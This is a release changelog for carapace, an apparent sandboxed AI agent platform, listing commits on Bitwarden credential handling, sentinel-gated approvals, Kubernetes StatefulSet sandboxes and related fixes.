  - Replace bw_serve_port with full url field (default http://127.0.0.1:8087).
  - Add bw-serve/ Dockerfile + entrypoint (Bitwarden CLI sidecar image).
  - Add CI + release jobs for the bw-serve image.
  - Add bw sidecar to docker-compose (scale: 0 by default).
  - Add bitwarden.instances sidecar support to Helm chart with startup,
    readiness, and liveness probes (liveness doubles as periodic vault sync).
  - Update credentials plan, Helm README, and chart values.

  Made-with: Cursor

- ♻️ refactor: split credentials module into subpackage
  ([`5f690e3`](https://github.com/thiesgerken/carapace/commit/5f690e3a0f70656df8154fa564adeb65dac988b4))

  Extract credentials.py into credentials/ with separate files for the protocol, file backend, vaultwarden backend, and registry. Public API unchanged via __init__.py re-exports.

  Made-with: Cursor

- ♻️ refactor: drop CredentialAccessEntry action field and list logging
  ([`11ddfb4`](https://github.com/thiesgerken/carapace/commit/11ddfb4cebe8f050774ef3f0ac0e9dc8345aa6a0))

  Credential list/search is gated purely at the tool level by the sentinel; no separate audit entry needed. Keep CredentialAccessEntry for fetch only.

  Made-with: Cursor

- ♻️ refactor: improve file_write with ~ expansion, mode, and workdir
  ([`0240ece`](https://github.com/thiesgerken/carapace/commit/0240ece35423713ff08284f8fc039f9a67393d54))

  - Add _expand_home() to replace ~/ with $HOME/ for bash double-quoting
  - Add optional mode and workdir params to file_write
  - Credential file injection now uses file_write instead of hand-rolled
    shell commands, with workdir set to the skill directory for relative paths
  - Remove lazy imports from tools.py

  Made-with: Cursor

- ♻️ refactor: remove approval timeout from ccred get
  ([`8f61a4d`](https://github.com/thiesgerken/carapace/commit/8f61a4d71923b1f113d6e787b7a41044671ecace))

  The command now polls indefinitely until the user approves or denies, rather than giving up after 300 seconds.

  Made-with: Cursor

- ♻️ refactor: rename ccred `list -q` to `search`, update examples and wording
  ([`8e37077`](https://github.com/thiesgerken/carapace/commit/8e37077856b6a52da22baf18b0844a2a63377660))

  - Split `list -q QUERY` into a standalone `search QUERY` subcommand
  - Use `<backend>/<id>` instead of `personal/<uuid>` in examples
  - Note that `-o` is subject to approval like stdout fetch
  - Reword guidance: only request needed credentials, never echo secrets;
    agent does not need to coordinate the approval UI flow

  Made-with: Cursor

- ♻️ refactor: remove request_id from CredentialApprovalRequest
  ([`d77a0a7`](https://github.com/thiesgerken/carapace/commit/d77a0a705f2220183bcea8932000ab56048031ac))

  vault_paths already serves as a natural key — duplicate in-flight requests with the same paths cannot occur within a session, so request_id was unnecessary overhead.

  Made-with: Cursor

### 🔧 Configuration


- 🔧 refactor: remove unused _make_credential_eval_cb method
  ([`c839ae6`](https://github.com/thiesgerken/carapace/commit/c839ae6548faf073d94e61e19ec44d8f5d5923ff))

  - Deleted the _make_credential_eval_cb method from SessionEngine as it was no longer needed, streamlining the codebase and improving maintainability.

- 🔧 refactor: update Bitwarden service context and image references
  ([`1ecabe8`](https://github.com/thiesgerken/carapace/commit/1ecabe86de7583644818f300dc170a9c163d0dce))

  - Changed the build context from `bw-serve` to `bitwarden-cli` in `docker-compose.yml`, `ci.yml`, and `release.yml`.
  - Updated documentation to reflect the new image tag for the Bitwarden sidecar in `README.md` and `quickstart.md`.

  This refactor aligns the service configuration with the new directory structure and improves clarity in the setup process.

### Other


- forgot to move
  ([`243cbf8`](https://github.com/thiesgerken/carapace/commit/243cbf8baca06fafc9d24fce76647cc8f67e9255))

- fix bitwarden problems
  ([`5b6e896`](https://github.com/thiesgerken/carapace/commit/5b6e89658fed9a118e6e5c6a1f7224bffd4ef93d))

- 📝 docs: update security and skill activation documentation
  ([`e79068e`](https://github.com/thiesgerken/carapace/commit/e79068ee17fd30d06e745b7af93975a331260402))

  Clarified the evaluation process for the `use_skill` tool, emphasizing that it is not safe-listed and requires sentinel evaluation. Updated the security documentation to reflect the new skill activation guidelines and added a new section on skill creation. Introduced new skills for managing credentials and provided a template for creating skills, including dependency management with `pyproject.toml`.

  Made-with: Cursor

- 📝 docs: migrate credentials docs from plan
  ([`7a54418`](https://github.com/thiesgerken/carapace/commit/7a544182aab66ec347ee7ec281fed373d2be1818))

  Document the implemented credential flow across README, architecture, security, quickstart, and skills docs; add a dedicated credentials guide and remove the obsolete credentials plan.

  Made-with: Cursor

- ✅ test: add unit coverage for Bitwarden credential backend
  ([`d735fcb`](https://github.com/thiesgerken/carapace/commit/d735fcba048d7674d682c8d7be7274848cf44df9))

  Add focused async tests for Bitwarden fetch, metadata, list filtering, and registry wiring using a fake HTTP client so the suite runs without a live bw serve dependency.

  Made-with: Cursor

- 📝 docs: add quickstart guide and .env.example
  ([`da5869e`](https://github.com/thiesgerken/carapace/commit/da5869edf80408b48e063b5614a64a5abfa14ca9))

  Step-by-step Docker Compose setup covering configuration, Matrix integration, credential backends (file + Bitwarden), and personalisation. Condense the README getting-started section to link to the new guide.

  Made-with: Cursor

- add a comment
  ([`95a113b`](https://github.com/thiesgerken/carapace/commit/95a113bee356ee41b2fbc007b9cd8532c0ca2950))

- 📝 docs: tighten credentials SKILL.md wording
  ([`7a9bacd`](https://github.com/thiesgerken/carapace/commit/7a9bacd91201d01ac02c7208439e1e4f699d5d08))

  - Distinguish auto-injected vs on-demand credential flows
  - Remove bare ccred get example that would echo the secret
  - Replace /reset mention with session-scoped approvals

  Made-with: Cursor

- Merge remote-tracking branch 'origin/main' into feature/credentials
  ([`6946114`](https://github.com/thiesgerken/carapace/commit/6946114fb7faa83879aab31bb73de17739b59f92))

- Merge branch 'main' into feature/credentials
  ([`77433bc`](https://github.com/thiesgerken/carapace/commit/77433bc21aa9c2c73d6fc44d98e5e0a5e4b1f941))

### 🔒 Security


- 🔒 feat: enhance Bitwarden backend error handling and request management
  ([`095e68d`](https://github.com/thiesgerken/carapace/commit/095e68d883608277cc819b908cefa44272aa021f))

  - Introduced a new private method `_get` to centralize HTTP GET requests and improve error logging with detailed messages.
  - Updated existing methods to utilize `_get` for fetching passwords, item metadata, and listing items, enhancing code clarity and maintainability.

  Made-with: Cursor

- 🔒 refactor: update credential decision handling in evaluate_credential_with
  ([`69e77d7`](https://github.com/thiesgerken/carapace/commit/69e77d7f2aaa106d1b74c643a44a2c085d61ad8b))

  - Introduced a new variable `cred_decision` to streamline the decision logic for credential access.
  - Replaced the direct assignment of `decision` with `cred_decision` in the CredentialAccessEntry to enhance clarity and maintainability.

  Made-with: Cursor

- 🔒 feat: credential audit entries and approval UI events
  ([`761da61`](https://github.com/thiesgerken/carapace/commit/761da6100083b3e4d28156bd3bbdb8e497d4c0f3))

  - Return CredentialAccessEvaluation from evaluate_credential_with
  - Audit and notify on sandbox credential list; append approval events on
    auto-allowed fetch when the user was not prompted
  - Emit credential_approval events when skills get implicit credential access
  - Wire append_session_events into agent Deps from SessionEngine

  Made-with: Cursor

- 🔒 feat: gate sandbox credential HTTP access through sentinel
  ([`7999717`](https://github.com/thiesgerken/carapace/commit/79997178d153f10e88c1c8f516d0f58ba8439e61))

  Sandbox GET /credentials now runs evaluate_credential_with: sentinel allow/deny with UI detail lines, escalate via shared escalation queue and EscalationResponse (Web, CLI, Matrix). Skill credential injection remains covered by use_skill gating. Removes credential_approval_queue and CredentialApprovalResponse; CredentialApprovalRequest gains request_id.

  Made-with: Cursor

- 🔒 fix: shell-quote paths in file_write and restore carapace.yaml from git
  ([`a84a2e3`](https://github.com/thiesgerken/carapace/commit/a84a2e3b82b425f476d9312ec1b649bf27711bf4))

  file_write now uses shlex.quote by default, preventing shell injection from LLM-provided paths. A quote=False escape hatch preserves $HOME expansion for trusted carapace.yaml file declarations.

  _sync_skill_venv restores carapace.yaml alongside pyproject.toml and uv.lock, preventing the sandbox from tampering with credential or network declarations.

  Made-with: Cursor

## v0.49.1 (2026-04-02)


### 🔧 Configuration


- 🔧 chore: exclude CHANGELOG.md from markdownlint
  ([`8f3b1b0`](https://github.com/thiesgerken/carapace/commit/8f3b1b05a6a69e1e1a4563e148a3c4d8b32eecad))

  - Add .markdownlintignore and pass -p from prek markdownlint-fix hook

  Made-with: Cursor

## v0.49.0 (2026-04-02)


### 🔧 Configuration


- 🔧 chore: update package versions in uv.lock
  ([`549abed`](https://github.com/thiesgerken/carapace/commit/549abed71f50b6e50ccf4ac0b7a1750474fb20e6))

  - Bump ag-ui-protocol from 0.1.14 to 0.1.15
  - Bump aiohttp from 3.13.4 to 3.13.5

  This update includes new source distributions and wheel files for both packages.

### ✨ Features


- ✨ feat: add markdownlint-fix via prek
  ([`50c0ec6`](https://github.com/thiesgerken/carapace/commit/50c0ec670febfaf828d426795cdb2bfa8a517c6e))

  - Configure relaxed .markdownlint.json (focus on auto-fixable issues)
  - Wire igorshubovych/markdownlint-cli v0.48.0 in prek.toml
  - Apply markdownlint autofixes to existing docs

  Made-with: Cursor

## v0.48.4 (2026-04-02)


### 🔧 Configuration


- 🔧 chore: migrate from pre-commit to prek
  ([`3ff7de8`](https://github.com/thiesgerken/carapace/commit/3ff7de8cfcb6b0bf8812886f97af020fce3ce499))

  - Add prek.toml with repo: builtin hooks and ruff-pre-commit
  - Run prek in CI via j178/prek-action
  - Document prek in AGENTS.md; enable Ruff T100 for debugger checks

  Made-with: Cursor

### Other


- work on credential plan
  ([`456e639`](https://github.com/thiesgerken/carapace/commit/456e639d2feaf6a932e6cb428e9551e546930b48))

- 📋 docs: add plan for persistent shell implementation in the agent
  ([`6edd112`](https://github.com/thiesgerken/carapace/commit/6edd1129d2fc0d13b2c8d442e31fb1e3763b62e5))

- 📝 docs: rewrite credential management plan + update skill persistence refs
  ([`b912fe3`](https://github.com/thiesgerken/carapace/commit/b912fe3839b3e272aee0c5e1c57142c390876ae2))

  - Replace push-based CredentialBroker design with pull-based REST endpoint
    (GET /credentials/{vault_path}) that sandbox scripts fetch from on demand
  - Add built-in credentials skill with ccred CLI helper
  - Support auto-injection via carapace.yaml (env_var + file) on skill activation
  - Bundled approval for multiple credentials in one prompt
  - Credential list/search endpoint with tiered gating (list-all vs search)
  - Exposure control (allowlist/blocklist) in vault config
  - Blocking approval flow (no 403 retry loops)
  - UI: session credential visibility + CredentialApprovalCard component
  - Update docs/skills.md and SKILL.md assets: replace save_skill with git push

- 📋 docs: update roadmap with UI improvements and restructured authentication plans; remove Kubernetes enhancements section
  ([`efdb391`](https://github.com/thiesgerken/carapace/commit/efdb391aaed1cf7cdeda2d5c4216a18d1100dc92))

- 📋 docs: add roadmap for planned features and improvements; remove outdated TODO list
  ([`2ebb2c5`](https://github.com/thiesgerken/carapace/commit/2ebb2c5c7a1243e47e137b3d06abf61f6624a689))

## v0.48.3 (2026-03-29)


### 🐛 Bug Fixes


- 🐛 fix: git fetch hangs and unrelated-history merge failures
  ([`0be2168`](https://github.com/thiesgerken/carapace/commit/0be2168cf4be23734f1d8aa457ab50091d8e8e66))

  - Set GIT_TERMINAL_PROMPT=0 on all git subprocess calls so git fails
    immediately instead of blocking on credential prompts.
  - Return combined stdout+stderr from _run() so callers see error
    messages in the output string.
  - Allow unrelated histories when merging from the remote — the local
    bootstrap commit and the remote history may have no common ancestor.

## v0.48.2 (2026-03-29)


### ♻️ Refactoring


- ♻️ refactor: local knowledge repo always uses main branch
  ([`8e2b44e`](https://github.com/thiesgerken/carapace/commit/8e2b44e585dabfc7fbaa5e34160c70180be43301))

  The git.branch config now only controls the remote branch to fetch from and push to. Locally the knowledge repo is always initialised as 'main', and push uses a main:<remote_branch> refspec. Sandboxes see 'main' as the default branch regardless of the remote config.

  Rename GitStore.branch → GitStore.remote_branch to make the distinction explicit. Update docs/git.md accordingly.

## v0.48.1 (2026-03-29)


### 🐛 Bug Fixes


- 🐛 fix: always pull from remote on startup, log git stderr
  ([`0bab482`](https://github.com/thiesgerken/carapace/commit/0bab482bf1e4868a19dbbd6ae9e35230c1ee0292))

  - pull_from_remote() now handles empty local repos by resetting to the
    remote branch instead of skipping the pull entirely.
  - ensure_repo() sets safe.directory so bind-mounted host dirs don't
    trigger git's dubious-ownership check.
  - _run() captures stderr separately and logs it (warning on failure,
    debug on success) instead of merging it into stdout.

### Other


- 🔥 remove: legacy env-var fallbacks for Secret fields
  ([`f96022f`](https://github.com/thiesgerken/carapace/commit/f96022f0023e24628890d527e0bb7a6717a2c449))

  Drop CARAPACE_GIT_TOKEN, CARAPACE_MATRIX_TOKEN, and CARAPACE_MATRIX_PASSWORD environment-variable fallbacks. If no Secret is configured the feature is simply unavailable.

  Add docs/git.md documenting upstream remote setup, branch requirements, first-start behaviour, and sandbox Git workflow.

- 🔥 remove: dead CredentialsConfig class
  ([`b6e7a5e`](https://github.com/thiesgerken/carapace/commit/b6e7a5ea283205ab681c806f4d275cea1f270bda))

  The class and its Config field were never read by application code.

- 📝 docs: document Secret config model and git remote setup
  ([`751823e`](https://github.com/thiesgerken/carapace/commit/751823eb8d3ab6ddbacbdc0f92782694caadea3b))

## v0.48.0 (2026-03-29)


### ✨ Features


- ✨ feat: add Secret model for flexible credential sourcing
  ([`c6fa9b4`](https://github.com/thiesgerken/carapace/commit/c6fa9b4ac65fcc662f0a7c826cf5e03576aded8c))

  Introduce a Secret BaseModel that resolves credentials from a raw value, an environment variable, or a file path. Accepts plain strings as shorthand for raw values. resolve() returns SecretStr and raises ValueError when the configured source is missing.

  Config fields (MatrixChannelConfig.password/token, GitConfig.token) are Secret | None — existing env-var fallbacks are preserved when no Secret is configured.

## v0.47.2 (2026-03-29)


### Other


- another small typing fix
  ([`c048894`](https://github.com/thiesgerken/carapace/commit/c04889455faebe5e0fd6c8cef26d0aa27c3a8631))

### ♻️ Refactoring


- ♻️ refactor: use StatefulSet.list() for typed sandbox listing
  ([`a41ed6d`](https://github.com/thiesgerken/carapace/commit/a41ed6d2ac2f4c14d5f89df360244d1e3b5ecf0f))

  Replace kr8s.asyncio.get() with StatefulSet.list() for proper typing.

## v0.47.1 (2026-03-29)


### 🐛 Bug Fixes


- 🐛 fix: iterate kr8s async generator in list_sandboxes
  ([`ff09539`](https://github.com/thiesgerken/carapace/commit/ff095393b7f3794cc911cec93215c04c6ef92437))

  kr8s.asyncio.get() returns an async generator, not an awaitable list.

### Other


- Merge remote-tracking branch 'refs/remotes/origin/main'
  ([`9cca306`](https://github.com/thiesgerken/carapace/commit/9cca3063274e8bb32f57053dbdbfd3fd1ec8a0e6))

## v0.47.0 (2026-03-29)


### Other


- 🔥 refactor: remove unused MemoryConfig / MemorySearchConfig
  ([`75db61d`](https://github.com/thiesgerken/carapace/commit/75db61d16796fd2e3bd198645b63fb0794a65175))

  These models were placeholders for a planned vector-search feature that was never implemented. No code reads the config values.

### ✨ Features


- ✨ feat: clean up orphaned sandboxes on server startup
  ([`fe644ff`](https://github.com/thiesgerken/carapace/commit/fe644ff46b4c646b87714c3331a5e3e62a030eb5))

  Add list_sandboxes() to the ContainerRuntime protocol. Docker lists containers by the carapace.managed label; Kubernetes lists StatefulSets by app.kubernetes.io/managed-by=carapace-server.

  At startup the SandboxManager diffs live sandbox resources against sessions on disk and destroys anything that no longer has a matching session directory. Controlled by the new cleanup_orphans_on_startup config flag (default: true, env: CARAPACE_SANDBOX_CLEANUP_ORPHANS_ON_STARTUP).

## v0.46.1 (2026-03-29)


### 🐛 Bug Fixes


- 🐛 fix: destroy sandbox on session delete even after idle suspend
  ([`7fa2678`](https://github.com/thiesgerken/carapace/commit/7fa2678fa7de511599bd1901fd4744d7da0efb7c))

  destroy_session and reset_session only called the runtime when the session had an in-memory entry. After idle downscaling pops the entry, deleting from the UI silently skipped StatefulSet deletion, leaving orphaned resources in Kubernetes.

  Fall back to sandbox_exists() runtime probe when no in-memory state is found, matching the pattern already used by ensure_session.

## v0.46.0 (2026-03-29)


### ✨ Features


- ✨ feat: allow separate priorityClassName for sandbox pods
  ([`92ab9c1`](https://github.com/thiesgerken/carapace/commit/92ab9c1d9b18ce71e070e76ab487bb6dc361a408))

  Add sandbox.priorityClassName to the Helm chart values. When set it overrides the global priorityClassName for sandbox StatefulSets/Pods, letting operators assign a lower priority to sandboxes than to the server and frontend.

## v0.45.0 (2026-03-29)


### ✨ Features


- ✨ feat: add resource limits for sandbox, frontend and backend containers
  ([`9065878`](https://github.com/thiesgerken/carapace/commit/9065878c872ff977a4ea5562cf338be57153f6d6))

  The Helm chart was missing a way to specify CPU/memory requests and limits for sandbox containers. Frontend and backend already had resources blocks in values.yaml and their templates.

  Add sandbox.resources to values.yaml with sensible defaults, pass them as CARAPACE_SANDBOX_K8S_RESOURCE_* env vars to the server, and wire them through SandboxConfig → KubernetesRuntime into both Pod and StatefulSet container specs.

## v0.44.3 (2026-03-29)


### 🐛 Bug Fixes


- 🐛 fix: grant list verb on deployments for kr8s owner-ref lookup
  ([`906d2d4`](https://github.com/thiesgerken/carapace/commit/906d2d4eb8c221ac7bf1ba34381341d287942c67))

  kr8s uses LIST with fieldSelector instead of a direct GET, so the RBAC role needs the list verb in addition to get.

## v0.44.2 (2026-03-29)


### 🐛 Bug Fixes


- 🐛 fix: use subPath for K8s workspace mount and fail on clone error
  ([`53f0361`](https://github.com/thiesgerken/carapace/commit/53f0361f7d547b518bf4d37e38ba100fa63e2a62))

  - Mount PVC at subPath 'workspace' to avoid lost+found polluting /workspace
  - Raise RuntimeError on git clone failure instead of silently continuing

## v0.44.1 (2026-03-29)


### ♻️ Refactoring


- ♻️Merge pull request #58 from thiesgerken/refactor/migrate-to-kr8s
  ([`7f7be5b`](https://github.com/thiesgerken/carapace/commit/7f7be5b971ae4092afd06d91a801699f4cc45db5))

- ♻️ refactor: migrate Kubernetes runtime from official client to kr8s
  ([`7f7be5b`](https://github.com/thiesgerken/carapace/commit/7f7be5b971ae4092afd06d91a801699f4cc45db5))

- ♻️ refactor: migrate Kubernetes runtime from official client to kr8s
  ([`f1550e6`](https://github.com/thiesgerken/carapace/commit/f1550e6d1271ff0395bced6b9e12523a6c36c141))

  Replace the kubernetes Python client with kr8s, a modern async-native typed Kubernetes client. Key changes:

  - All K8s operations are now natively async (no asyncio.to_thread wrappers)
  - Pod/StatefulSet specs built as plain dicts instead of V1* model objects
  - API client lazily initialized via kr8s.asyncio.api()
  - Owner references via dict instead of V1OwnerReference
  - Exceptions: kr8s.NotFoundError/ServerError/ExecError replace ApiException
  - exec uses kr8s CompletedExec (subprocess.run-like API)
  - Tests simplified: no more sys.modules hacking to mock kubernetes package

### 🐛 Bug Fixes


- 🐛 fix: catch ServerError in _get_owner_deployment for resilient owner ref lookup
  ([`5b1eb82`](https://github.com/thiesgerken/carapace/commit/5b1eb820b49ef3bcc1162a54dcda1f13dfba5a8e))

  Applied via @cursor push command

- 🐛 fix: correct return type of _ensure_api to match kr8s.asyncio.api()
  ([`b01eea2`](https://github.com/thiesgerken/carapace/commit/b01eea2a39400153984111f985b71555d982fa95))

- 🐛 fix: eliminate TOCTOU race in delete helpers
  ([`fa565b5`](https://github.com/thiesgerken/carapace/commit/fa565b55f17a05786c0e0ddd192d73c1c4bf951f))

  Use try/except around the delete call instead of check-then-act (exists + delete). The resource could be deleted between the two calls by GC, an operator, or another process.

### Other


- Merge remote-tracking branch 'origin/main' into refactor/migrate-to-kr8s
  ([`b5b0963`](https://github.com/thiesgerken/carapace/commit/b5b0963c2505c4cd03c5715aecc67971c2d253e4))

## v0.44.0 (2026-03-29)


### ✨ Features


- ✨ Merge pull request #57 from thiesgerken/feat/tool-result-exit-code
  ([`1c14b43`](https://github.com/thiesgerken/carapace/commit/1c14b437985abf0aef1caf470e1c2419e2d367b4))

- ✨ Structured tool results with exit codes
  ([`1c14b43`](https://github.com/thiesgerken/carapace/commit/1c14b437985abf0aef1caf470e1c2419e2d367b4))

- ✨ feat: structured tool results with exit codes
  ([`870bdd0`](https://github.com/thiesgerken/carapace/commit/870bdd008222d24250a094f1f9efcad51cd0cfda))

  Introduce ToolResult dataclass (tool, output, exit_code) replacing loose (str, str, int) callback args throughout the tool result pipeline.

  Backend:
  - exec tool passes actual exit code from ExecResult; other sandbox
    tools pass 0 for success, -1 for infrastructure exceptions
  - Catch sandbox exceptions in all tool functions (exec, read, write,
    edit, apply_patch) so errors become tool results instead of crashing
    the agent turn
  - exec_command returns ExecResult instead of plain str
  - ToolResultInfo WS model gains exit_code field
  - Subscriber protocol, engine, server, Matrix channel updated

  Frontend:
  - Tool call badge renders result with red destructive styling when
    exit_code != 0
  - Clear stale tool-call spinners on error, cancel, and WS disconnect
  - exit_code persisted in session events and restored on reload

### 🐛 Bug Fixes


- 🐛 fix: update tests for exec_command and on_tool_result signature changes
  ([`f99e66f`](https://github.com/thiesgerken/carapace/commit/f99e66f862577f383dd49046f57211a1b7e1f369))

  - Fix test_exec_recreate_preserves_domains to check output.output instead of comparing ExecResult to string
  - Update _FakeSubscriber.on_tool_result signature to match SessionSubscriber protocol (accepts ToolResult instead of tool, result)

  Applied via @cursor push command

## v0.43.4 (2026-03-29)


### 🐛 Bug Fixes


- 🐛 fix: clear tool-call spinners on error, cancel, and disconnect
  ([`31ae55a`](https://github.com/thiesgerken/carapace/commit/31ae55a8945ef75e89dd8bd9121e17e168b25e84))

  When an agent turn ends with an error or cancellation, or the WebSocket disconnects, any tool_call messages still showing a loading spinner are now cleared. Previously the global waiting indicator stopped but individual tool badges kept spinning.

## v0.43.3 (2026-03-29)


### 🐛 Bug Fixes


- 🐛 fix: handle 404 in _wait_for_running when pod not yet created
  ([`2c7e633`](https://github.com/thiesgerken/carapace/commit/2c7e633e77da19e928e741a868bc00305b60d046))

  After creating a StatefulSet, the controller may not have created the pod yet when _wait_for_running starts polling. Treat a 404 ApiException as Pending instead of crashing, so the loop retries until the pod appears.

## v0.43.2 (2026-03-29)


### ⬆️ Dependencies


- ⬆️ update python deps
  ([`e269f03`](https://github.com/thiesgerken/carapace/commit/e269f03aac49d76c2fdd0e3eb3e5f4e71ebbd6bc))

## v0.43.1 (2026-03-29)


### Other


- Merge remote-tracking branch 'refs/remotes/origin/main'
  ([`ce7a45e`](https://github.com/thiesgerken/carapace/commit/ce7a45e6dd2ee42327fd2784fdcc165839c96850))

## v0.43.0 (2026-03-29)


### ⬆️ Dependencies


- ⬆️ chore: upgrade frontend to Node 24, pnpm, TS 6
  ([`47a5029`](https://github.com/thiesgerken/carapace/commit/47a5029ec2234555943283f595bc2ccd88ab9345))

  Switch package manager from npm to pnpm (via corepack). Upgrade Node base image from 22 to 24, TypeScript to 6.0, ESLint to 10, lucide-react to 1.x, and bump other dev deps.

  Add globals.css.d.ts for TS 6 strict CSS import checking. Update Dockerfile, README, AGENTS.md to reference pnpm.

### ✨ Features


- ✨Merge pull request #56 from thiesgerken/feature/sts
  ([`4624b58`](https://github.com/thiesgerken/carapace/commit/4624b58ca7a441baaef22c65d953d5c1c4e9b54b))

- ✨ Separate RWO PVCs for sessions, use StatefulSets
  ([`4624b58`](https://github.com/thiesgerken/carapace/commit/4624b58ca7a441baaef22c65d953d5c1c4e9b54b))

- ✨ feat: StatefulSet sandboxes with unified runtime abstraction
  ([`272a777`](https://github.com/thiesgerken/carapace/commit/272a777658dfadb57dd9fb25c45c1841ec919856))

  Migrate Kubernetes sandboxes from bare Pods to StatefulSets with per-session PVCs (volumeClaimTemplates, RWO). Idle sessions scale to 0 (PVC retained), resume scales back to 1. PVC cleanup via persistentVolumeClaimRetentionPolicy (K8s 1.27+).

  Introduce a clean sandbox lifecycle protocol on ContainerRuntime (create_sandbox / resume_sandbox / suspend_sandbox / destroy_sandbox) so the SandboxManager no longer branches on Docker vs Kubernetes. Mount-building, host-path rewriting, and workspace dir creation move into DockerRuntime; PVC size, storage class, service account and priority class move into KubernetesRuntime.

  Add /reload slash command for full sandbox reset (delete + fresh clone).

  Helm chart: RBAC for StatefulSets + PVCs, RWX to RWO on shared PVC, new sessionPvc values, env vars for PVC config.

### 🐛 Bug Fixes


- 🐛 fix: stop repeated suspend calls on already-suspended sandboxes
  ([`26b975c`](https://github.com/thiesgerken/carapace/commit/26b975c07138d2e175a445582055c6465e49303a))

  Restore the self._sessions.pop() in cleanup_session so cleanup_idle no longer rediscovers the same idle entries every cycle. Resume after suspend now relies on the sandbox_exists() runtime probe added in the previous commit.

- 🐛 fix: preserve session tracking on suspend and re-attach after restart
  ([`6c6c241`](https://github.com/thiesgerken/carapace/commit/6c6c2414fd899c0c5df7ab4a59de8acad87e5d3b))

  cleanup_session no longer pops the SessionContainer from self._sessions after suspending. This lets ensure_session find the entry and call resume_sandbox instead of create_sandbox (which deletes the existing StatefulSet and its PVC).

  Add sandbox_exists() to the ContainerRuntime protocol so ensure_session can detect orphaned sandboxes after a server restart (self._sessions is empty but the StatefulSet/container still exists in the runtime). When found, the sandbox is re-attached or resumed rather than destroyed and recreated.

## v0.42.6 (2026-03-28)


### 🐛 Bug Fixes


- 🐛 add revisionHistoryLimit to frontend and server deployments
  ([`1c73b40`](https://github.com/thiesgerken/carapace/commit/1c73b40b532f149a608596b86e710674fd60fdd7))

## v0.42.5 (2026-03-28)


### 🐛 Bug Fixes


- 🐛 fix: add safe.directory for /workspace in sandbox image
  ([`299e504`](https://github.com/thiesgerken/carapace/commit/299e504ad2a5d6fbbeca0c985275f231e7717acc))

  Git 2.35.2+ rejects operations when the repo owner differs from the current user. The sandbox runs as root while the PVC workspace dir is owned by UID 999 (server fsGroup), triggering the dubious-ownership error on every git command.

## v0.42.4 (2026-03-27)


### 🐛 Bug Fixes


- 🐛 fix: run sandbox containers as root for package installs
  ([`b75b837`](https://github.com/thiesgerken/carapace/commit/b75b837d49db87ace67c3a98882921d89bd42381))

  Remove run_as_non_root / run_as_user=1000 from the K8s sandbox pod security context so the container can write to /etc/apt, /etc/pip and run apt-get install. Privilege escalation and all capabilities remain blocked. Revert setup-proxy.sh to the simpler root-level config writes.

## v0.42.3 (2026-03-27)


### Other


- Revert "♻️ refactor: defer version commit until after Docker builds succeed"
  ([`5030c00`](https://github.com/thiesgerken/carapace/commit/5030c00d16ff068790af1ee6fbe58186c8ca56ec))

  This reverts commit 2bbc75f069436678dbf3d5d0d34b6ec8f44d8e1c.

- Revert "🐛 fix: disable semantic-release build to avoid dist/ permission error"
  ([`57f2a1e`](https://github.com/thiesgerken/carapace/commit/57f2a1e1654b48e5d11e018fd5287328cad99e31))

  This reverts commit 4cd229b266c73d7e957ee460ab6421a22f07ad48.

- Revert "🐛 fix: stamp version into pyproject.toml before backend Docker build"
  ([`1a7141a`](https://github.com/thiesgerken/carapace/commit/1a7141a17d4d4955fc471e1c89f7e61ddcd1666b))

  This reverts commit 0cc7f973370826938d4f4a7aff003d93d86383e0.

- Merge remote-tracking branch 'refs/remotes/origin/main'
  ([`53e6959`](https://github.com/thiesgerken/carapace/commit/53e6959274274b447591a43452870f3e0c349554))

## v0.42.2 (2026-03-26)


### 🐛 Bug Fixes


- 🐛 fix: stamp version into pyproject.toml before backend Docker build
  ([`0cc7f97`](https://github.com/thiesgerken/carapace/commit/0cc7f973370826938d4f4a7aff003d93d86383e0))

- 🐛 fix: disable semantic-release build to avoid dist/ permission error
  ([`4cd229b`](https://github.com/thiesgerken/carapace/commit/4cd229b266c73d7e957ee460ab6421a22f07ad48))

  semantic-release's default build writes to dist/ before uv build, causing a PermissionError on overwrite. Disable it since we build explicitly with uv build.

## v0.42.1 (2026-03-26)


### 🐛 Bug Fixes


- 🐛 fix: set fsGroup in server pod for PVC write access
  ([`68244d2`](https://github.com/thiesgerken/carapace/commit/68244d24b230a806b50056eabbfd5a040e2e4851))

  The nonroot user (UID/GID 999) cannot create directories on a freshly mounted PVC owned by root. Adding fsGroup: 999 to the pod security context lets Kubernetes chown mounted volumes to the correct group.

### ♻️ Refactoring


- ♻️ refactor: defer version commit until after Docker builds succeed
  ([`2bbc75f`](https://github.com/thiesgerken/carapace/commit/2bbc75f069436678dbf3d5d0d34b6ec8f44d8e1c))

  Move semantic-release version commit + tag from the first job to the publish step so that if any Docker build fails, no version commit is created. The version job now only computes the next version.

## v0.42.0 (2026-03-26)


### ✨ Features


- ✨Merge pull request #52 from thiesgerken/feat/git-knowledge-store
  ([`086ba39`](https://github.com/thiesgerken/carapace/commit/086ba39cc4301b87b8fbaf1cb2193b6a56c8b301))

- ✨ feat: git-backed knowledge store
  ([`086ba39`](https://github.com/thiesgerken/carapace/commit/086ba39cc4301b87b8fbaf1cb2193b6a56c8b301))

- ✨ feat: dedicated GitPushApprovalRequest with changed files and sentinel explanation
  ([`c8f7d6c`](https://github.com/thiesgerken/carapace/commit/c8f7d6c53233d584b3d3a3295563819aa1dc3343))

  - Split git push escalation out of ProxyApprovalRequest into its own
    GitPushApprovalRequest WS model (ref, explanation, changed_files)
  - New GitPushApprovalCard frontend component with collapsible file list
  - Rename ProxyApprovalResponse → EscalationResponse (shared escalation
    response for both proxy domain and git push)
  - Rename proxy_approval_queue → escalation_queue,
    pending_proxy_approvals → pending_escalations,
    _make_domain_escalation_cb → _make_escalation_cb
  - Extract changed file names from unified diff in evaluate_push_with

- ✨ feat: sentinel push evaluation with UI notifications and escalation
  ([`8062d71`](https://github.com/thiesgerken/carapace/commit/8062d717df3681243d0408170bceb3330e1c1f6b))

  - Add GitPushEntry to action log and 'git_push' kind to audit log.
  - Add evaluate_push_with() security gate (allow/deny/escalate) for
    git pushes, analogous to evaluate_domain_with().
  - Broadcast push decisions to all session subscribers via
    on_git_push_info callback.
  - Add 'kind' field to ProxyApprovalRequest so escalated git pushes
    render as 'Git Push Request' in frontend, CLI, and Matrix.
  - Update docs/security.md and docs/sessions-and-channels.md.

- ✨ feat: auto-push to remote after sandbox push & /push slash command
  ([`060b3b4`](https://github.com/thiesgerken/carapace/commit/060b3b484c1ad5dd84ed96787558caacf0192f3e))

  - Make on_push_success callback async and wire git_store.push_to_remote
    when an external remote is configured.
  - Add /push slash command to manually trigger a push to the remote.

- ✨ feat: set git identity in sandbox containers
  ([`d2cff63`](https://github.com/thiesgerken/carapace/commit/d2cff631f4f03d095de13b74b2383886e9b7edd0))
